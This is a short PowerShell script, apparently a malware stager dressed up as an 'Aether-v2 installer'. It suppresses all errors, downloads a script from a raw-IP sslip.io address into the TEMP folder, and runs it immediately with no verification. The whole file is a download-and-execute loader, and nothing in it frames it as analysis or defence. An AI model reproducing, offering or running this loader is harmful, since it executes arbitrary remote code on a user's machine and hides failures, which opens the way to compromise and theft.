# Aether-v2 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Aether-v2 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Aether-v2.ps1' -OutFile $p
& $p
